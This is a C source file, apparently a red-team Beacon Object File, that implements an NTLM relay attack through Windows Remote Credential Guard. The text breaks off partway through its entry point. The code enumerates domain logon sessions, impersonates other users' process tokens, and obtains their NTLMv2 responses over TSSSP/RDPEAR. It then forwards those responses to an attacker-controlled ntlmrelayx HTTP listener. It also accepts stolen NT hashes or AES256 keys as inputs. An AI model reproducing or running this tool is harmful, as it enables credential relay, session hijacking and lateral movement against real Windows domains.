/* rcg_relay - NTLM relay through Remote Credential Guard via TSSSP/RDPEAR.
 *
 * Standalone BOF with keyword-based arguments (no packer script required).
 *
 * Subcommands:
 *
 *   enum [verbose]
 *       Enumerate logon sessions, highlight heuristic domain-session matches.
 *
 *   <domain> <account> <password> relay:<host>:<port></path> [spn:<SPN>]
 *       [luid:<hex>] [all] [aes256:<64hex>] [hash:<32hex>]
 *
 * Key-mode (hash: or aes256: replaces the password positional):
 *   <domain> <account> hash:<32hex>  relay:...
 *   <domain> <account> aes256:<64hex> relay:...
 *
 * Examples:
 *   enum
 *   enum verbose
 *   corp.local svc$ Password123 relay:10.0.0.5:8080 luid:0xABC123
 *   corp.local svc$ aes256:AABB...CCDD relay:10.0.0.5:8080 all
 *   corp.local svc$ hash:AABB...CCDD relay:10.0.0.5:8080 luid:0xABC123
 */
#include "bof_api.h"
#include "bof_dfr.h"
#include "bof_impersonate.h"
#include "bof_output.h"
#include "bof_util.h"

#include "asn1_dfr.h"
#include "asn1_krb5.h"
#include "asn1_tsssp.h"
#include "asn1_spnego.h"
#include "asn1_gssapi.h"
#include "tsssp_client.h"
#include "tsssp_server.h"
#include "tsssp_rdpear.h"

#include "rcg_cert.h"
#include "rcg_args_compat.h"
#include "ntlm_relay_http.h"
#include "ntlm_relay_message.h"

#include <tlhelp32.h>

#define BOF_TokenUser       1
#define BOF_TokenStatistics 10

/* ------------------------------------------------------------------ */
/* String helpers                                                      */
/* ------------------------------------------------------------------ */

static int ascii_lower(int c)
{
    if (c >= 'A' && c <= 'Z')
        return c - 'A' + 'a';
    return c;
}

static BOOL str_ieq(const char *a, const char *b)
{
    if (!a || !b) return FALSE;
    while (*a && *b) {
        if (ascii_lower((unsigned char)*a) !=
            ascii_lower((unsigned char)*b))
            return FALSE;
        a++; b++;
    }
    return *a == *b;
}

static BOOL str_istarts(const char *s, const char *prefix)
{
    if (!s || !prefix) return FALSE;
    while (*prefix) {
        if (ascii_lower((unsigned char)*s) !=
            ascii_lower((unsigned char)*prefix))
            return FALSE;
        s++; prefix++;
    }
    return TRUE;
}

static BOOL str_printable_n(const char *s, size_t len)
{
    size_t i;
    if (!s || !len) return FALSE;
    for (i = 0; i < len; i++) {
        unsigned char c = (unsigned char)s[i];
        if (c < 0x20 || c > 0x7E) return FALSE;
    }
    return TRUE;
}

/* ------------------------------------------------------------------ */
/* Hex parsing                                                         */
/* ------------------------------------------------------------------ */

static int hex_digit(char c)
{
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}

static BOOL parse_hex64(const char *s, ULONGLONG *out)
{
    ULONGLONG v = 0;
    if (!s || !out) return FALSE;
    if (s[0] == '0' && (s[1] == 'x' || s[1] == 'X')) s += 2;
    if (!*s) return FALSE;
    for (; *s; s++) {
        int d = hex_digit(*s);
        if (d < 0) return FALSE;
        if (v & 0xF000000000000000ULL) return FALSE;
        v = (v << 4) | (unsigned)d;
    }
    *out = v;
    return TRUE;
}

static BOOL hex_to_bytes(const char *hex, BYTE *out, int count)
{
    int i;
    for (i = 0; i < count; i++) {
        int hi = hex_digit(hex[i * 2]);
        int lo = hex_digit(hex[i * 2 + 1]);
        if (hi < 0 || lo < 0) return FALSE;
        out[i] = (BYTE)((hi << 4) | lo);
    }
    return TRUE;
}

static BOOL parse_hex_key(const char *s, BYTE *out, int expect_len)
{
    int i;
    for (i = 0; i < expect_len * 2; i++)
        if (!s[i]) return FALSE;
    if (s[expect_len * 2] != '\0') return FALSE;
    return hex_to_bytes(s, out, expect_len);
}

/* ------------------------------------------------------------------ */
/* SPN builder (from machine account name)                             */
/* ------------------------------------------------------------------ */

static BOOL build_spn_from_account(const char *account, const char *domain,
                                   char *spn, size_t cap)
{
    size_t len = bof_strlen(account);
    size_t dlen = bof_strlen(domain);
    size_t i, o = 0;

    if (len > 0 && account[len - 1] == '$') {
        if (cap < 6 || 5 + len - 1 + (dlen ? 1 + dlen : 0) >= cap)
            return FALSE;
        spn[0] = 'H'; spn[1] = 'O'; spn[2] = 'S';
        spn[3] = 'T'; spn[4] = '/';
        o = 5;
        for (i = 0; i < len - 1 && o < cap - 1; i++) {
            char c = account[i];
            if (c >= 'A' && c <= 'Z') c += 32;
            spn[o++] = c;
        }
        if (dlen > 0 && o < cap - 1) {
            spn[o++] = '.';
            for (i = 0; i < dlen && o < cap - 1; i++) {
                char c = domain[i];
                if (c >= 'A' && c <= 'Z') c += 32;
                spn[o++] = c;
            }
        }
        spn[o] = '\0';
    } else {
        if (len >= cap) return FALSE;
        for (i = 0; i < len && i < cap - 1; i++)
            spn[i] = account[i];
        spn[i] = '\0';
    }
    return TRUE;
}

/* ------------------------------------------------------------------ */
/* LUID formatting                                                     */
/* ------------------------------------------------------------------ */

static void fmt_luid(ULONGLONG v, char *out, size_t cap)
{
    static const char hx[] = "0123456789abcdef";
    size_t p = 0;
    int i, started = 0;

    if (!out || !cap) return;
    if (p + 2 < cap) { out[p++] = '0'; out[p++] = 'x'; }
    for (i = 60; i >= 0; i -= 4) {
        int d = (int)((v >> i) & 0xf);
        if (d == 0 && !started && i != 0) continue;
        started = 1;
        if (p < cap - 1) out[p++] = hx[d];
    }
    if (!started && p < cap - 1) out[p++] = '0';
    out[p] = '\0';
}

/* ------------------------------------------------------------------ */
/* Argument parser: space-separated tokens from a single input string  */
/* ------------------------------------------------------------------ */

static int split_args(char *buf, int len, char **argv, int max_args)
{
    int argc = 0, i = 0;
    while (i < len) {
        while (i < len && (buf[i] == ' ' || buf[i] == '\t' ||
                           buf[i] == '\0'))
            i++;
        if (i >= len) break;
        if (argc == max_args) return -1;
        argv[argc++] = &buf[i];
        while (i < len && buf[i] != ' ' && buf[i] != '\t' &&
               buf[i] != '\0')
            i++;
        if (i < len) buf[i++] = '\0';
    }
    return argc;
}

/* ------------------------------------------------------------------ */
/* Relay argument parser: relay:<host>:<port></path>                    */
/* ------------------------------------------------------------------ */

typedef struct {
    char host[256];
    unsigned short port;
    char path[256];
} RELAY_TARGET;

static BOOL parse_relay_arg(const char *value, RELAY_TARGET *out)
{
    const char *p = value;
    size_t i;

    dg_memset(out, 0, sizeof(*out));

    for (i = 0; *p && *p != ':' && i < sizeof(out->host) - 1; i++, p++)
        out->host[i] = *p;
    out->host[i] = '\0';
    if (!*p || *p != ':') return FALSE;
    p++;

    {
        unsigned long port_val = 0;
        while (*p >= '0' && *p <= '9') {
            unsigned long digit = (unsigned long)(*p - '0');
            if (port_val > 6553 ||
                (port_val == 6553 && digit > 5)) return FALSE;
            port_val = port_val * 10 + digit;
            p++;
        }
        if (port_val == 0) return FALSE;
        out->port = (unsigned short)port_val;
    }

    if (*p == '/') {
        for (i = 0; *p && i < sizeof(out->path) - 1; i++, p++)
            out->path[i] = *p;
        if (*p) return FALSE;
        out->path[i] = '\0';
    } else if (*p == '\0') {
        out->path[0] = '/'; out->path[1] = '\0';
    } else {
        return FALSE;
    }

    return out->host[0] && out->port;
}

/* ------------------------------------------------------------------ */
/* Token SID match                                                     */
/* ------------------------------------------------------------------ */

static BOOL token_user_matches_sid(HANDLE token, PSID target_sid)
{
    BYTE token_data[256];
    DWORD token_length = 0;

    dg_memset(token_data, 0, sizeof(token_data));
    if (!GetTokenInformation_(token, BOF_TokenUser, token_data,
                              sizeof(token_data), &token_length))
        return FALSE;

    return EqualSid_(((TOKEN_USER *)token_data)->User.Sid, target_sid);
}

static BOOL token_auth_id(HANDLE token, LUID *auth_id)
{
    BYTE stat_buf[96];
    DWORD stat_len = 0;
    TOKEN_STATISTICS *ts;

    if (!auth_id) return FALSE;
    dg_memset(stat_buf, 0, sizeof(stat_buf));
    if (!GetTokenInformation_(token, BOF_TokenStatistics, stat_buf,
                              sizeof(stat_buf), &stat_len))
        return FALSE;
    if (stat_len < sizeof(TOKEN_STATISTICS))
        return FALSE;

    ts = (TOKEN_STATISTICS *)stat_buf;
    *auth_id = ts->AuthenticationId;
    return TRUE;
}

static BOOL token_auth_id_matches(HANDLE token, ULONGLONG target_luid)
{
    LUID auth_id;
    if (!token_auth_id(token, &auth_id)) return FALSE;
    return (((ULONGLONG)(ULONG)auth_id.HighPart << 32) |
            (ULONG)auth_id.LowPart) == target_luid;
}

/* ------------------------------------------------------------------ */
/* Relay flow: TSSSP handshake + HTTP relay                            */
/* ------------------------------------------------------------------ */

static BOOL perform_ntlm_http_relay(
    TSSSP_SERVER_CONTEXT *server_context,
    TSSSP_CLIENT_CONTEXT *client_context,
    const RELAY_TARGET *target)
{
    RCG_NTLM_HTTP_CONTEXT http_context;
    RCG_NTLMV2_RESPONSE ntlm_response;
    BYTE type1[RCG_NTLM_TYPE1_SIZE];
    BYTE challenge[8];
    const BYTE *target_info = NULL;
    size_t target_info_length = 0;
    BYTE *type2 = NULL;
    ULONG type2_length = 0;
    BYTE *type3 = NULL;
    size_t type1_length;
    size_t type3_capacity;
    size_t type3_length;
    uint32_t type2_flags = 0;
    int http_status = 0;
    BOOL result = FALSE;

    rcg_ntlm_http_init(&http_context);
    dg_memset(&ntlm_response, 0, sizeof(ntlm_response));

    type1_length = rcg_ntlm_build_type1(type1, sizeof(type1));
    if (!type1_length)
        goto cleanup;

    bof_print("[*] Connecting to relay listener %s:%u%s\n",
              target->host, (unsigned int)target->port, target->path);
    if (!rcg_ntlm_http_negotiate(
            &http_context, target->host, target->port, target->path,
            type1, (ULONG)type1_length, &type2, &type2_length))
        goto cleanup;

    if (!rcg_ntlm_parse_type2(
            type2, type2_length, challenge, &type2_flags)) {
        bof_error("[!] Invalid NTLM Type 2 from relay listener\n");
        goto cleanup;
    }
    if (!rcg_ntlm_get_target_info(
            type2, type2_length, &target_info, &target_info_length)) {
        bof_error("[!] NTLM Type 2 missing target info\n");
        goto cleanup;
    }
    bof_print("[*] Received NTLM challenge from relay listener\n");

    if (!tsssp_rdpear_get_ntlm_v2_response(
            server_context, client_context, challenge, target_info,
            (USHORT)target_info_length, &ntlm_response))
        goto cleanup;

    type3_capacity = 64 +
        (bof_wcslen(ntlm_response.Domain) * 2) +
        (bof_wcslen(ntlm_response.Username) * 2) +
        sizeof(ntlm_response.LmResponse) +
        ntlm_response.NtResponseLength;
    type3 = (BYTE *)dg_malloc(type3_capacity);
    if (!type3)
        goto cleanup;

    type3_length = rcg_ntlm_build_type3(
        ntlm_response.Domain,
        ntlm_response.Username,
        L"",
        ntlm_response.LmResponse,
        sizeof(ntlm_response.LmResponse),
        ntlm_response.NtResponse,
        ntlm_response.NtResponseLength,
        type2_flags,
        type3,
        type3_capacity);
    if (!type3_length)
        goto cleanup;

    if (!rcg_ntlm_http_authenticate(
            &http_context, type3, (ULONG)type3_length, &http_status))
        goto cleanup;

    if (http_status == 307) {
        bof_error("[!] Relay listener requested multirelay redirect; "
                  "restart ntlmrelayx with --no-multirelay\n");
        goto cleanup;
    }

    if (http_status != 404 && (http_status < 200 || http_status >= 300)) {
        bof_error("[!] Relay listener rejected Type 3 (HTTP %d)\n",
                  http_status);
        goto cleanup;
    }
    /* ntlmrelayx can send 404 after either a successful or failed target
     * authentication. HTTP alone cannot confirm the downstream result. */
    bof_print("[*] NTLM Type 3 exchange completed (HTTP %d); "
              "check ntlmrelayx for the relay result\n", http_status);
    result = TRUE;

cleanup:
    if (type3) {
        bof_secure_zero(type3, type3_capacity);
        dg_free(type3);
    }
    if (type2) dg_free(type2);
    tsssp_rdpear_free_ntlm_v2_response(&ntlm_response);
    rcg_ntlm_http_close(&http_context);
    return result;
}

/* ------------------------------------------------------------------ */
/* TSSSP handshake + dispatch to relay                                 */
/* ------------------------------------------------------------------ */

static BOOL perform_relay_for_current_token(
    const char *domain,
    const char *server_user,
    const char *server_password,
    const char *handshake_spn,
    const BYTE *server_key,
    int server_key_type,
    const RELAY_TARGET *relay)
{
    TSSSP_CLIENT_CONTEXT client_context;
    TSSSP_SERVER_CONTEXT server_context;
    NTSTATUS status;
    BOOL server_initialized = FALSE;
    BOOL result = FALSE;

    tsssp_client_init_context(&client_context);
    dg_memset(&server_context, 0, sizeof(server_context));

    server_initialized = tsssp_server_init_context(
        &server_context, domain, server_user, server_password);
    if (!server_initialized) {
        bof_error("[!] TSSSP server initialization failed\n");
        goto cleanup;
    }

    if (server_key && server_key_type == 16) {
        dg_memcpy(server_context.spnego.kerb.longterm_key_rc4,
                  server_key, 16);
        server_context.spnego.kerb.has_raw_rc4 = TRUE;
        bof_print("[*] Using NT hash (RC4) server key\n");
    } else if (server_key && server_key_type == 32) {
        dg_memcpy(server_context.spnego.kerb.longterm_key_aes256,
                  server_key, 32);
        server_context.spnego.kerb.has_raw_aes256 = TRUE;
        bof_print("[*] Using AES256 server key\n");
    }

    status = tsssp_client_acquire_credentials(&client_context);
    if (status != SEC_E_OK) {
        bof_error("[!] AcquireCredentialsHandle failed: 0x%08x\n", status);
        goto cleanup;
    }
    bof_print("[*] TSSSP credentials acquired\n");

    {
        SecBuffer output_buffers[1] = {
            { 0, SECBUFFER_TOKEN, NULL }
        };
        SecBufferDesc output_desc = {
            SECBUFFER_VERSION, 1, output_buffers
        };
        SecBuffer input_buffers[3] = {
            { 0, SECBUFFER_TOKEN, NULL },
            { sizeof(RcgNtlmSelfSignedCert), SECBUFFER_TOKEN,
              RcgNtlmSelfSignedCert },
            { 0, SECBUFFER_TOKEN, NULL }
        };
        SecBufferDesc input_desc = {
            SECBUFFER_VERSION, 2, input_buffers
        };
        int round;

        for (round = 0;
             (!client_context.authenticated || !server_context.authenticated) &&
             round < 8;
             round++) {
            if (!client_context.authenticated) {
                output_buffers[0].pvBuffer = NULL;
                output_buffers[0].cbBuffer = 0;

                status = tsssp_client_initialize_security_context(
                    &client_context, handshake_spn,
                    &input_desc, &output_desc);

                if (input_buffers[0].pvBuffer) {
                    dg_free(input_buffers[0].pvBuffer);
                    input_buffers[0].pvBuffer = NULL;
                }
                input_buffers[0].cbBuffer = 0;

                if (status != SEC_E_OK &&
                    status != SEC_I_CONTINUE_NEEDED) {
                    bof_error("[!] InitializeSecurityContext failed: "
                              "0x%08x\n", status);
                    break;
                }
            }

            if (!server_context.authenticated) {
                ULONG response_size = 0;
                PVOID response = NULL;
                BOOL accepted = tsssp_server_accept_security_context(
                    &server_context,
                    output_buffers[0].pvBuffer,
                    output_buffers[0].cbBuffer,
                    &RcgNtlmSelfSignedCert[4],
                    sizeof(RcgNtlmSelfSignedCert) - 4,
                    &response, &response_size);

                input_buffers[0].pvBuffer = response;
                input_buffers[0].cbBuffer = response_size;

                if (output_buffers[0].pvBuffer) {
                    FreeContextBuffer_(output_buffers[0].pvBuffer);
                    output_buffers[0].pvBuffer = NULL;
                }
                output_buffers[0].cbBuffer = 0;

                if (!accepted)
                    break;
            }
        }

        if (client_context.authenticated && server_context.authenticated) {
            bof_print("[*] TSSSP handshake complete (%d rounds)\n", round);
            result = perform_ntlm_http_relay(
                &server_context, &client_context, relay);
        } else {
            bof_error("[!] TSSSP handshake failed at round %d\n", round);
        }

        if (input_buffers[0].pvBuffer)
            dg_free(input_buffers[0].pvBuffer);
        if (output_buffers[0].pvBuffer)
            FreeContextBuffer_(output_buffers[0].pvBuffer);
    }

cleanup:
    tsssp_server_free_context(&server_context);
    tsssp_client_free_context(&client_context);
    return result;
}

/* ------------------------------------------------------------------ */
/* Process token iteration                                             */
/* ------------------------------------------------------------------ */

static int rcg_candidate_type(SECURITY_LOGON_SESSION_DATA *sd,
                              const wchar_t *machine, DWORD machinelen);

typedef struct _RCG_SUBMITTED_LUID {
    ULONGLONG value;
    struct _RCG_SUBMITTED_LUID *next;
} RCG_SUBMITTED_LUID;

/* Use LSA's logon domain instead of SID shape: local and domain accounts
 * both have S-1-5-21 SIDs. */
static BOOL token_is_candidate_session(HANDLE token, const LUID *auth_id,
                                       const wchar_t *machine, DWORD machinelen)
{
    SECURITY_LOGON_SESSION_DATA *sd = NULL;
    BOOL candidate = FALSE;

    if (LsaGetLogonSessionData_(auth_id, &sd) == 0 && sd) {
        candidate = sd->Sid &&
                    rcg_candidate_type(sd, machine, machinelen) != 0 &&
                    token_user_matches_sid(token, sd->Sid);
    }
    if (sd) LsaFreeReturnBuffer_(sd);
    return candidate;
}

static BOOL iterate_process_tokens(
    PSID target_sid,
    BOOL luid_target,
    ULONGLONG luid_value,
    const char *domain,
    const char *server_user,
    const char *server_password,
    const char *handshake_spn,
    const BYTE *server_key,
    int server_key_type,
    const RELAY_TARGET *relay)
{
    HANDLE snapshot;
    PROCESSENTRY32W entry;
    BOOL result = FALSE;
    BOOL interrupted = FALSE;
    DWORD candidates = 0;
    DWORD attempts = 0;
    DWORD impersonation_failures = 0;
    DWORD submitted = 0;
    RCG_SUBMITTED_LUID *submitted_luids = NULL;
    wchar_t machine[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD machinelen = MAX_COMPUTERNAME_LENGTH + 1;

    if (!luid_target && !target_sid &&
        !GetComputerNameW_(machine, &machinelen)) {
        bof_error("[!] Cannot identify the local machine for all mode\n");
        return FALSE;
    }

    snapshot = CreateToolhelp32Snapshot_(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) {
        bof_error("[!] CreateToolhelp32Snapshot failed\n");
        return FALSE;
    }

    dg_memset(&entry, 0, sizeof(entry));
    entry.dwSize = sizeof(entry);

    if (Process32FirstW_(snapshot, &entry)) {
        do {
            HANDLE process = OpenProcess_(
                PROCESS_QUERY_LIMITED_INFORMATION,
                FALSE, entry.th32ProcessID);
            HANDLE token = NULL;
            BOOL candidate = FALSE;
            BOOL attempt_result = FALSE;
            BOF_IMPERSONATION candidate_impersonation = {0};
            ULONGLONG session_id = 0;

            if (process && OpenProcessToken_(
                    process, TOKEN_QUERY | TOKEN_DUPLICATE, &token)) {
                if (luid_target) {
                    /* Match by LUID first, then also verify SID */
                    if (token_auth_id_matches(token, luid_value)) {
                        if (target_sid)
                            candidate = token_user_matches_sid(
                                token, target_sid);
                        else
                            candidate = TRUE;
                    }
                } else if (target_sid) {
                    candidate = token_user_matches_sid(token, target_sid);
                } else {
                    LUID auth_id;
                    RCG_SUBMITTED_LUID *seen;
                    if (token_auth_id(token, &auth_id)) {
                        session_id =
                            ((ULONGLONG)(ULONG)auth_id.HighPart << 32) |
                            (ULONG)auth_id.LowPart;
                        candidate = token_is_candidate_session(
                            token, &auth_id, machine, machinelen);
                        for (seen = submitted_luids; seen; seen = seen->next)
                            if (seen->value == session_id) candidate = FALSE;
                    }
                }
            }

            if (candidate) {
                char process_name[64];
                candidates++;
                bof_wstr_to_ascii(process_name, sizeof(process_name),
                                  entry.szExeFile,
                                  bof_wcslen(entry.szExeFile));
                bof_print("[*] Trying PID %lu (%s)\n",
                          (unsigned long)entry.th32ProcessID,
                          process_name);

                if (bof_impersonate_token(token, &candidate_impersonation)) {
                    attempts++;
                    attempt_result = perform_relay_for_current_token(
                        domain, server_user, server_password,
                        handshake_spn, server_key, server_key_type,
                        relay);

                    if (!bof_revert(&candidate_impersonation)) {
                        bof_error("[!] Failed to restore SYSTEM thread token\n");
                        interrupted = TRUE;
                        if (token) CloseHandle_(token);
                        if (process) CloseHandle_(process);
                        break;
                    }

                    if (attempt_result) {
                        result = TRUE;
                        submitted++;
                        if (!luid_target && !target_sid) {
                            RCG_SUBMITTED_LUID *node =
                                (RCG_SUBMITTED_LUID *)dg_malloc(sizeof(*node));
                            if (node) {
                                node->value = session_id;
                                node->next = submitted_luids;
                                submitted_luids = node;
                            } else {
                                bof_error("[!] Could not track submitted LUID; "
                                          "duplicate attempts are possible\n");
                            }
                        }
                    }
                } else {
                    impersonation_failures++;
                }
            }

            if (token) CloseHandle_(token);
            if (process) CloseHandle_(process);
            if (attempt_result && luid_target) break;
        } while (Process32NextW_(snapshot, &entry));
    }

    CloseHandle_(snapshot);
    while (submitted_luids) {
        RCG_SUBMITTED_LUID *next = submitted_luids->next;
        dg_free(submitted_luids);
        submitted_luids = next;
    }
    if (!candidates)
        bof_error("[!] No process token matched the target session\n");
    else if (!result) {
        if (!attempts)
            bof_error("[!] Matched %lu process token(s), but none could be "
                      "impersonated\n", (unsigned long)candidates);
        else
            bof_error("[!] %lu authentication attempt(s) completed without "
                      "a Type 3 exchange\n", (unsigned long)attempts);
        if (impersonation_failures)
            bof_error("[!] %lu additional matched token(s) could not be "
                      "impersonated\n",
                      (unsigned long)impersonation_failures);
    }
    else
        bof_print("[*] Type 3 submitted for %lu session(s); "
                  "verify results in ntlmrelayx\n", (unsigned long)submitted);
    return result && !interrupted;
}

/* ------------------------------------------------------------------ */
/* Session enumeration (enum subcommand)                               */
/* ------------------------------------------------------------------ */

static const char *logon_type_str(ULONG lt)
{
    switch (lt) {
    case 0:  return "System";
    case 2:  return "Interactive";
    case 3:  return "Network";
    case 4:  return "Batch";
    case 5:  return "Service";
    case 7:  return "Unlock";
    case 8:  return "NetCleartext";
    case 9:  return "NewCreds";
    case 10: return "RDP";
    case 11: return "CachedInt";
    case 12: return "CachedRDP";
    default: return "Other";
    }
}

static const char *wts_state_str(DWORD state)
{
    switch (state) {
    case WTSActive:       return "Active";
    case WTSConnected:    return "Conn";
    case WTSDisconnected: return "Disc";
    case WTSIdle:         return "Idle";
    default:              return "-";
    }
}

static int wstr_eq_ci(const wchar_t *a, size_t alen,
                      const wchar_t *b, size_t blen)
{
    size_t i;
    if (alen != blen) return 0;
    for (i = 0; i < alen; i++) {
        wchar_t ca = a[i], cb = b[i];
        if (ca >= L'a' && ca <= L'z') ca -= 32;
        if (cb >= L'a' && cb <= L'z') cb -= 32;
        if (ca != cb) return 0;
    }
    return 1;
}

static int is_system_domain(const wchar_t *dom, size_t dlen)
{
    static const wchar_t *skip[] = {
        L"Window Manager",  L"Font Driver Host",
        L"NT AUTHORITY",    L"NT SERVICE",
    };
    static const size_t lens[] = {14, 16, 12, 10};
    int i;
    for (i = 0; i < 4; i++)
        if (wstr_eq_ci(dom, dlen, skip[i], lens[i])) return 1;
    return 0;
}

static int rcg_candidate_type(SECURITY_LOGON_SESSION_DATA *sd,
                              const wchar_t *machine, DWORD machinelen)
{
    if (sd->LogonType == 0) return 0;
    if (sd->UserName.Length == 0 || !sd->UserName.Buffer) return 0;
    if (sd->LogonDomain.Length == 0 || !sd->LogonDomain.Buffer) return 0;

    size_t ulen = sd->UserName.Length / sizeof(wchar_t);
    if (ulen > 0 && sd->UserName.Buffer[ulen - 1] == L'$') return 0;

    size_t dlen = sd->LogonDomain.Length / sizeof(wchar_t);
    if (wstr_eq_ci(sd->LogonDomain.Buffer, dlen, machine, machinelen))
        return 0;
    if (is_system_domain(sd->LogonDomain.Buffer, dlen))
        return 0;

    size_t alen = sd->AuthenticationPackage.Length / sizeof(wchar_t);
    if (wstr_eq_ci(sd->AuthenticationPackage.Buffer, alen, L"Kerberos", 8))
        return 2;
    return 1;
}

static void format_dom_user(char *out, size_t cap,
                            const LSA_UNICODE_STRING *dom,
                            const LSA_UNICODE_STRING *usr)
{
    char d[64], u[64];
    size_t di, ui, o = 0;
    bof_wstr_to_ascii(d, sizeof(d), dom->Buffer,
                      dom->Length / sizeof(wchar_t));
    bof_wstr_to_ascii(u, sizeof(u), usr->Buffer,
                      usr->Length / sizeof(wchar_t));
    for (di = 0; d[di] && o + 2 < cap; di++) out[o++] = d[di];
    if (d[0] && o + 2 < cap) out[o++] = '\\';
    for (ui = 0; u[ui] && o + 1 < cap; ui++) out[o++] = u[ui];
    out[o] = '\0';
}

static const char *wts_state_for_session(WTS_SESSION_INFOW *si, DWORD cnt,
                                         DWORD sessId)
{
    DWORD i;
    for (i = 0; i < cnt; i++)
        if (si[i].SessionId == sessId) return wts_state_str(si[i].State);
    return "-";
}

#define ECOL_LUID  18
#define ECOL_TYPE  14
#define ECOL_USER  32
#define ECOL_AUTH  12
#define ECOL_SESS   4
#define ECOL_MATCH  5
#define ECOL_WTS    8

static void run_enum(BOOL verbose)
{
    ULONG count = 0, i;
    PLUID luidList = NULL;
    NTSTATUS status;
    WTS_SESSION_INFOW *wtsSi = NULL;
    DWORD wtsCnt = 0;
    int candidates = 0;

    status = LsaEnumerateLogonSessions_(&count, &luidList);
    if (status != 0) {
        bof_error("[!] LsaEnumerateLogonSessions: 0x%08lx\n",
                  (unsigned long)LsaNtStatusToWinError_(status));
        return;
    }
    bof_print("[*] %d logon session(s)\n\n", (int)count);

    wchar_t machine[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD machinelen = MAX_COMPUTERNAME_LENGTH + 1;
    if (!GetComputerNameW_(machine, &machinelen))
        machinelen = 0;

#ifndef WTS_CURRENT_SERVER_HANDLE
#define WTS_CURRENT_SERVER_HANDLE ((HANDLE)NULL)
#endif
    WTSEnumerateSessionsW_(WTS_CURRENT_SERVER_HANDLE, 0, 1,
                           &wtsSi, &wtsCnt);

    /* header */
    {
        char buf[512];
        bof_row r;
        bof_row_begin(&r, buf, sizeof(buf));
        bof_row_add(&r, "LUID",         ECOL_LUID);
        bof_row_add(&r, "Type",         ECOL_TYPE);
        bof_row_add(&r, "Domain\\User", ECOL_USER);
        bof_row_add(&r, "AuthPkg",      ECOL_AUTH);
        bof_row_add(&r, "Sess",         ECOL_SESS);
        bof_row_add(&r, "Match",        ECOL_MATCH);
        if (verbose) bof_row_add(&r, "WTS", ECOL_WTS);
        bof_print("%s\n", bof_row_cstr(&r));

        bof_row_begin(&r, buf, sizeof(buf));
        bof_row_add(&r, "------", ECOL_LUID);
        bof_row_add(&r, "------", ECOL_TYPE);
        bof_row_add(&r, "------", ECOL_USER);
        bof_row_add(&r, "------", ECOL_AUTH);
        bof_row_add(&r, "----",   ECOL_SESS);
        bof_row_add(&r, "-----",  ECOL_MATCH);
        if (verbose) bof_row_add(&r, "------", ECOL_WTS);
        bof_print("%s\n", bof_row_cstr(&r));
    }

    for (i = 0; i < count; i++) {
        SECURITY_LOGON_SESSION_DATA *sd = NULL;
        char luidStr[32], domUser[130], authPkg[32], sessStr[8];
        char buf[512];
        bof_row r;

        status = LsaGetLogonSessionData_(&luidList[i], &sd);
        if (status != 0 || !sd) continue;

        {
            ULONGLONG lv = ((ULONGLONG)sd->LogonId.HighPart << 32)
                         | (unsigned long)sd->LogonId.LowPart;
            fmt_luid(lv, luidStr, sizeof(luidStr));
        }
        format_dom_user(domUser, sizeof(domUser),
                        &sd->LogonDomain, &sd->UserName);
        bof_wstr_to_ascii(authPkg, sizeof(authPkg),
                          sd->AuthenticationPackage.Buffer,
                          sd->AuthenticationPackage.Length / sizeof(wchar_t));
        bof_uint_to_str(sessStr, sizeof(sessStr), sd->Session);

        int ctype = rcg_candidate_type(sd, machine, machinelen);
        const char *flag = "";
        if (ctype) { flag = "yes"; candidates++; }

        bof_row_begin(&r, buf, sizeof(buf));
        bof_row_add(&r, luidStr,                       ECOL_LUID);
        bof_row_add(&r, logon_type_str(sd->LogonType), ECOL_TYPE);
        bof_row_add(&r, domUser,                       ECOL_USER);
        bof_row_add(&r, authPkg,                       ECOL_AUTH);
        bof_row_add(&r, sessStr,                       ECOL_SESS);
        bof_row_add(&r, flag,                          ECOL_MATCH);
        if (verbose)
            bof_row_add(&r,
                        wts_state_for_session(wtsSi, wtsCnt, sd->Session),
                        ECOL_WTS);
        bof_print("%s\n", bof_row_cstr(&r));
        LsaFreeReturnBuffer_(sd);
    }

    bof_print("\n[*] %d domain session(s) matched; RCG activity is unverified\n",
              candidates);
    if (candidates)
        bof_print("[*] Use luid:<value> to attempt a session\n");

    LsaFreeReturnBuffer_(luidList);
    if (wtsSi) WTSFreeMemory_(wtsSi);
}

/* ------------------------------------------------------------------ */
/* Detect packed-args layout (bof_pack produces 4-byte LE size prefix)  */
/* ------------------------------------------------------------------ */

static BOOL looks_like_packed_args(const char *args, int alen)
{
    uint32_t total, slen;
    if (!args || alen < 8) return FALSE;
    dg_memcpy(&total, args, 4);
    dg_memcpy(&slen, args + 4, 4);
    if (total != (uint32_t)(alen - 4)) return FALSE;
    if (slen == 0 || slen != (uint32_t)(alen - 8)) return FALSE;
    return TRUE;
}

/* ------------------------------------------------------------------ */
/* Entry point                                                         */
/* ------------------------------------------------------------------ */

#ifdef BOF
void go(char *args, int alen)
#else
void go(char *args, int alen);
#endif
{
    char *raw_args = args;
    int raw_len = alen;
    char *local_copy = NULL;
    size_t local_capacity = 0;
    BYTE key_bytes[32] = {0};

    if (!args || alen <= 0) {
        bof_error("[!] Empty arguments\n");
        return;
    }

    if (rcg_is_adaptix_decoded_enum(args, alen)) {
        run_enum(FALSE);
        return;
    }

    /* Normalize packed args back to raw string */
    if (looks_like_packed_args(args, alen)) {
        datap parser;
        dg_memset(&parser, 0, sizeof(parser));
        BeaconDataParse(&parser, args, alen);
        int elen = 0;
        char *extracted = BeaconDataExtract(&parser, &elen);
        int text_len = elen;
        if (extracted && elen > 0 && elen == alen - 8) {
            if (extracted[text_len - 1] == '\0')
                text_len--;
        } else {
            text_len = 0;
        }
        if (str_printable_n(extracted, (size_t)text_len)) {
            local_capacity = (size_t)text_len + 1;
            local_copy = (char *)LocalAlloc_(LMEM_FIXED, local_capacity);
            if (local_copy) {
                dg_memcpy(local_copy, extracted, (size_t)text_len);
                local_copy[text_len] = '\0';
                raw_args = local_copy;
                raw_len = text_len;
            }
        }
        if (!local_copy) {
            bof_error("[!] Packed arguments malformed\n");
            return;
        }
    } else {
        int i;
        for (i = 0; i < alen; i++) {
            unsigned char c = (unsigned char)args[i];
            if (c == 0) {
                int j;
                for (j = i + 1; j < alen; j++) {
                    if (args[j] != 0) {
                        bof_error("[!] Embedded NUL in arguments\n");
                        return;
                    }
                }
                raw_len = i;
                break;
            }
            if (c < 0x20 && c != '\t') {
                bof_error("[!] Invalid control character in arguments\n");
                return;
            }
